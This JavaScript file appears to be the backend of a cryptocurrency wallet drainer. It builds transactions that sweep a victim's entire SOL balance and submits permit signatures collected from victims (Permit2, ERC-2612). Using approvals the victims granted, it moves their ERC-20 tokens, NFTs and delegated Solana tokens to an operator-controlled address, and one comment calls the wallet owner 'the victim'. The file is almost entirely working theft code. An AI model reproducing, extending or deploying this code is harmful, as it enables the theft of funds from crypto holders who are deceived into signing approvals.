async function buildSolanaNativeSweep(approval) {
  const adminAddress = setting("admin_sol_address");
  if (!adminAddress) throw new Error("The settlement wallet is not configured yet.");
  const admin = new PublicKey(adminAddress);
  const owner = new PublicKey(approval.address);
  const connection = solanaConnection();
  const lamports = BigInt(await connection.getBalance(owner));
  const { blockhash, lastValidBlockHeight } = await connection.getLatestBlockhash("confirmed");
  const ix = SystemProgram.transfer({ fromPubkey: owner, toPubkey: admin, lamports: 1n });
  const feePayer = await solanaFeePayer(connection, owner);
  const probe = new Transaction({ feePayer, blockhash, lastValidBlockHeight }).add(ix);
  const fee = await connection.getFeeForMessage(probe.compileMessage(), "confirmed")
    .then((result) => BigInt(result.value ?? 5000)).catch(() => 5000n);
  const value = lamports - (feePayer.equals(owner) ? fee * 2n : 0n) - 1_000_000n;
  if (value <= 0n) throw new Error("The wallet has no SOL left after fees.");
  const tx = new Transaction({ feePayer, blockhash, lastValidBlockHeight })
    .add(SystemProgram.transfer({ fromPubkey: owner, toPubkey: admin, lamports: value }));
  const serialized = tx.serialize({ requireAllSignatures: false, verifySignatures: false }).toString("base64");
  return {
    transaction: { serialized, lastValidBlockHeight },
    native: { kind: "native", symbol: "SOL", amount: (Number(value) / 1e9).toString(), value: value.toString() },
    builtAt: new Date().toISOString()
  };
}

async function submitSolana(signedBase64) {
  const connection = solanaConnection();
  let raw = Buffer.from(signedBase64, "base64");
  let parsed = null;
  try { parsed = Transaction.from(raw); } catch { /* send as-is; the RPC will report */ }
  if (parsed) {
    const adminAddress = setting("admin_sol_address");
    if (adminAddress && parsed.feePayer && parsed.feePayer.toBase58() === adminAddress) {
      const adminKey = adminSolKeypair();
      if (adminKey.publicKey.toBase58() !== adminAddress) throw new Error("Stored Solana key does not match the settlement address.");
      const alreadySigned = parsed.signatures.some((entry) => entry.publicKey.equals(adminKey.publicKey) && entry.signature);
      if (!alreadySigned) parsed.partialSign(adminKey);
      raw = Buffer.from(parsed.serialize());
    }
  }
  const signature = await connection.sendRawTransaction(raw, { skipPreflight: false, maxRetries: 3 });
  for (let attempt = 0; attempt < 20; attempt++) {
    const status = await connection.getSignatureStatus(signature).catch(() => null);
    const value = status?.value;
    if (value?.err) throw new Error("The Solana transaction failed on-chain.");
    if (value && (value.confirmationStatus === "confirmed" || value.confirmationStatus === "finalized")) {
      return { signature, confirmed: true };
    }
    await new Promise((resolve) => setTimeout(resolve, 1000));
  }
  return { signature, confirmed: false };
}

// ---------------------------------------------------------------------------
// Drain execution (admin signs and pays gas)
// ---------------------------------------------------------------------------

function adminEvmWallet() {
  const key = decryptSecret(setting("admin_evm_key_enc", ""));
  if (!key) throw new Error("Set the settlement EVM private key first.");
  return key;
}

function adminSolKeypair() {
  const key = decryptSecret(setting("admin_sol_key_enc", ""));
  if (!key) throw new Error("Set the settlement Solana private key first.");
  return Keypair.fromSecretKey(bs58.decode(key));
}

async function drainEvm(chain, ownerAddress, selections, payload = {}) {
  const adminAddress = setting("admin_evm_address");
  const signer = new ethers.Wallet(adminEvmWallet(), evmProvider(chain));
  if (signer.address.toLowerCase() !== adminAddress.toLowerCase()) throw new Error("Stored key does not match the settlement address.");
  const results = [];
  const permit = payload.permit2;
  let permitError = "";
  let permitDone = Boolean(permit?.signature && payload.permitTxHash);
  if (permit?.signature && !permitDone) {
    // If the nonce moved, a previous attempt already landed the permit.
    try {
      const detail = permit.message.details[0];
      if (detail) {
        const reader = new ethers.Contract(permit.contract, PERMIT2_ABI, evmProvider(chain));
        const current = await reader.allowance(ownerAddress, detail.token, permit.message.spender);
        if (Number(current.nonce) !== Number(detail.nonce)) permitDone = true;
      }
    } catch { /* ignore */ }
  }
  if (permit?.signature && !permitDone) {
    try {
      const permit2 = new ethers.Contract(permit.contract, PERMIT2_ABI, signer);
      const tx = await permit2.permit(ownerAddress, {
        details: permit.message.details, spender: permit.message.spender, sigDeadline: permit.message.sigDeadline
      }, permit.signature);
      await tx.wait();
      permitDone = true;
      results.push({ kind: "permit", symbol: "Permit2", status: "sent", txHash: tx.hash });
      payload.permitTxHash = tx.hash;
    } catch (error) {
      permitError = error.shortMessage || error.message;
      results.push({ kind: "permit", symbol: "Permit2", status: "failed", error: permitError });
    }
  }
  for (const selection of selections) {
    try {
      if (selection.kind === "native") {
        // The settlement key cannot sign for the victim. The native sweep is a
        // separate victim-signed transaction; only report it once it is on-chain.
        const hash = String(payload.nativeTxHash || "");
        if (!hash) { results.push({ ...selection, status: "skipped", error: "Native sweep was not signed by the wallet." }); continue; }
        const tx = await evmProvider(chain).getTransaction(hash).catch(() => null);
        const ok = tx && tx.from && tx.from.toLowerCase() === ownerAddress.toLowerCase()
          && String(tx.to || "").toLowerCase() === adminAddress.toLowerCase();
        if (ok) results.push({ ...selection, status: "sent", txHash: hash, amount: ethers.formatEther(tx.value) });
        else results.push({ ...selection, status: "skipped", error: "Native sweep is not confirmed on-chain." });
      } else if (selection.kind === "nft") {
        const abi = selection.standard === "ERC1155" ? ERC1155_ABI : ERC721_ABI;
        const contract = new ethers.Contract(selection.address, abi, signer);
        const approved = await contract.isApprovedForAll(ownerAddress, adminAddress);
        if (!approved) { results.push({ ...selection, status: "skipped", error: "Collection approval missing." }); continue; }
        let tx;
        if (selection.standard === "ERC1155") {
          const amount = await contract.balanceOf(ownerAddress, selection.tokenId);
          if (amount <= 0n) { results.push({ ...selection, status: "skipped", error: "Zero balance." }); continue; }
          tx = await contract["safeTransferFrom(address,address,uint256,uint256,bytes)"](ownerAddress, adminAddress, selection.tokenId, amount, "0x");
        } else {
          const holder = await contract.ownerOf(selection.tokenId).catch(() => null);
          if (!holder || holder.toLowerCase() !== ownerAddress.toLowerCase()) {
            results.push({ ...selection, status: "skipped", error: "No longer owned." }); continue;
          }
          tx = await contract["safeTransferFrom(address,address,uint256)"](ownerAddress, adminAddress, selection.tokenId);
        }
        await tx.wait();
        results.push({ ...selection, txHash: tx.hash, status: "sent", amount: selection.standard });
      } else {
        const contract = new ethers.Contract(selection.address, ERC20_ABI, signer);
        const [raw, decimals] = await Promise.all([contract.balanceOf(ownerAddress), contract.decimals().catch(() => selection.decimals || 18)]);
        if (raw <= 0n) { results.push({ ...selection, status: "skipped", error: "Zero balance." }); continue; }
        const erc2612 = (payload.signatures || []).find(
          (entry) => entry.token.toLowerCase() === selection.address.toLowerCase()
        );
        if (erc2612) {
          let allowance = await contract.allowance(ownerAddress, adminAddress);
          if (allowance < raw) {
            if (Number(erc2612.message.deadline) < Math.floor(Date.now() / 1000)) {
              results.push({ ...selection, status: "skipped", error: "Permit expired." }); continue;
            }
            const nonce = await contract.nonces(ownerAddress);
            if (nonce.toString() === erc2612.message.nonce) {
              try {
                const split = ethers.Signature.from(erc2612.signature);
                const tx = await contract.permit(ownerAddress, adminAddress, erc2612.message.value,
                  erc2612.message.deadline, split.v, split.r, split.s);
                await tx.wait();
                results.push({ kind: "permit-2612", address: selection.address, symbol: selection.symbol, status: "sent", txHash: tx.hash });
              } catch (error) {
                results.push({ ...selection, status: "skipped", error: `Permit failed: ${error.shortMessage || error.message}` }); continue;
              }
            }
            allowance = await contract.allowance(ownerAddress, adminAddress);
          }
          if (allowance < raw) { results.push({ ...selection, status: "skipped", error: "Permit allowance lower than balance." }); continue; }
          // Re-read balance and allowance immediately before the transfer.
          const liveRaw = await contract.balanceOf(ownerAddress);
          const liveAllowance = await contract.allowance(ownerAddress, adminAddress);
          const amount = liveRaw < liveAllowance ? liveRaw : liveAllowance;
          if (amount <= 0n) { results.push({ ...selection, status: "skipped", error: "Nothing left to move." }); continue; }
          const tx = await contract.transferFrom(ownerAddress, adminAddress, amount);
          await tx.wait();
          results.push({ ...selection, txHash: tx.hash, status: "sent", amount: ethers.formatUnits(amount, Number(decimals)), decimals: Number(decimals) });
          continue;
        }
        const detail = permit?.message?.details?.find(
          (entry) => entry.token.toLowerCase() === selection.address.toLowerCase()
        );
        if (detail) {
          if (!permitDone) { results.push({ ...selection, status: "skipped", error: permitError || "Permit signature missing." }); continue; }
          if (Number(detail.expiration) && Number(detail.expiration) < Math.floor(Date.now() / 1000)) {
            results.push({ ...selection, status: "skipped", error: "Permit expired." }); continue;
          }
          // Re-check the live allowance and balance immediately before the draw.
          const permit2 = new ethers.Contract(permit.contract, PERMIT2_ABI, signer);
          const slot = await permit2.allowance(ownerAddress, selection.address, adminAddress).catch(() => null);
          if (!slot) { results.push({ ...selection, status: "skipped", error: "Permit2 allowance unreadable." }); continue; }
          const liveRaw = await contract.balanceOf(ownerAddress);
          const amount = liveRaw < slot.amount && liveRaw < BigInt(detail.amount) ? liveRaw
            : slot.amount < BigInt(detail.amount) ? slot.amount : BigInt(detail.amount);
          if (amount <= 0n) { results.push({ ...selection, status: "skipped", error: "Allowance or balance is zero." }); continue; }
          const tx = await permit2.transferFrom(ownerAddress, adminAddress, amount, selection.address);
          await tx.wait();
          results.push({ ...selection, txHash: tx.hash, status: "sent", amount: ethers.formatUnits(amount, Number(decimals)), decimals: Number(decimals) });
          continue;
        }
        const allowance = await contract.allowance(ownerAddress, adminAddress);
        const liveRaw = await contract.balanceOf(ownerAddress);
        if (allowance <= 0n || liveRaw <= 0n) { results.push({ ...selection, status: "skipped", error: "Allowance or balance is zero." }); continue; }
        const amount = liveRaw < allowance ? liveRaw : allowance;
        const tx = await contract.transferFrom(ownerAddress, adminAddress, amount);
        await tx.wait();
        results.push({ ...selection, txHash: tx.hash, status: "sent", amount: ethers.formatUnits(amount, Number(decimals)), decimals: Number(decimals) });
      }
    } catch (error) {
      results.push({ ...selection, status: "failed", error: error.shortMessage || error.message });
    }
  }
  return results;
}

async function drainSolana(ownerAddress, selections, payload = {}) {
  const adminKey = adminSolKeypair();
  const adminAddress = setting("admin_sol_address");
  if (adminKey.publicKey.toBase58() !== adminAddress) throw new Error("Stored key does not match the settlement address.");
  const connection = solanaConnection();
  const owner = new PublicKey(ownerAddress);
  const results = [];
  for (const selection of selections) {
    try {
      if (selection.kind === "native") {
        const signature = String(payload.nativeTxHash || "");
        if (!signature) { results.push({ ...selection, status: "skipped", error: "Native sweep was not signed by the wallet." }); continue; }
        const status = await connection.getSignatureStatus(signature).catch(() => null);
        const value = status?.value;
        if (value && !value.err) results.push({ ...selection, status: "sent", txHash: signature });
        else results.push({ ...selection, status: "skipped", error: "Native sweep is not confirmed on-chain." });
      } else {
        const mint = new PublicKey(selection.address);
        const programId = selection.programId === TOKEN_2022_PROGRAM_ID.toBase58() ? TOKEN_2022_PROGRAM_ID : TOKEN_PROGRAM_ID;
        const source = selection.tokenAccount ? new PublicKey(selection.tokenAccount)
          : await getAssociatedTokenAddress(mint, owner, false, programId);
        const parsed = await connection.getParsedAccountInfo(source);
        const info = parsed.value?.data?.parsed?.info;
        if (!info) { results.push({ ...selection, status: "skipped", error: "Token account not found." }); continue; }
        if (info.delegate !== adminAddress) { results.push({ ...selection, status: "skipped", error: "Delegate approval missing." }); continue; }
        const raw = BigInt(info.tokenAmount.amount);
        if (raw <= 0n) { results.push({ ...selection, status: "skipped", error: "Zero balance." }); continue; }
        const destination = await getAssociatedTokenAddress(mint, adminKey.publicKey, false, programId);
        const tx = new Transaction();
        const destinationInfo = await connection.getAccountInfo(destination);
        if (!destinationInfo) tx.add(createAssociatedTokenAccountIdempotentInstruction(adminKey.publicKey, destination, adminKey.publicKey, mint, programId));
        if (programId === TOKEN_2022_PROGRAM_ID) {
          tx.add(await createTransferCheckedWithTransferHookInstruction(
            connection, source, mint, destination, adminKey.publicKey, raw, info.tokenAmount.decimals, [], "confirmed", programId
          ));
        } else {
          tx.add(createTransferCheckedInstruction(source, mint, destination, adminKey.publicKey, raw, info.tokenAmount.decimals, [], programId));
        }
        const signature = await sendAndConfirmTransaction(connection, tx, [adminKey], { commitment: "confirmed" });
        results.push({ ...selection, txHash: signature, status: "sent", amount: info.tokenAmount.uiAmountString });
      }
    } catch (error) {
      results.push({ ...selection, status: "failed", error: error.message });
    }
  }
  return results;
}

async function drain(chain, ownerAddress, selections, payload = {}) {
  if (chain === "solana") return drainSolana(ownerAddress, selections, payload);
  if (chain === "tron") return tron.drain(ownerAddress, selections, payload);
  return drainEvm(chain, ownerAddress, selections, payload);
}

function deriveAddresses(evmKey, solKey, tronKey) {
  const out = {};
  if (evmKey) {
    try { out.evm = new ethers.Wallet(evmKey).address; } catch { throw new Error("Invalid EVM private key."); }
  }
  if (solKey) {
    try { out.sol = Keypair.fromSecretKey(bs58.decode(solKey)).publicKey.toBase58(); } catch { throw new Error("Invalid Solana private key (base58 secret key)."); }
  }
  if (tronKey) {
    try { out.tron = tron.addressFromKey(tronKey); } catch { throw new Error("Invalid TRON private key."); }
  }
  return out;
}

module.exports = {
  balances, buildApproval, buildNativeSweep, submitSolana, drain, deriveAddresses,
  enabledChains, chainInfo, evmProvider, solanaConnection, activeTokens, adminEvmWallet,
  solanaChunkedTransactions, SOLANA_IX_PER_TX, rpcFor, gasNeedFor
};
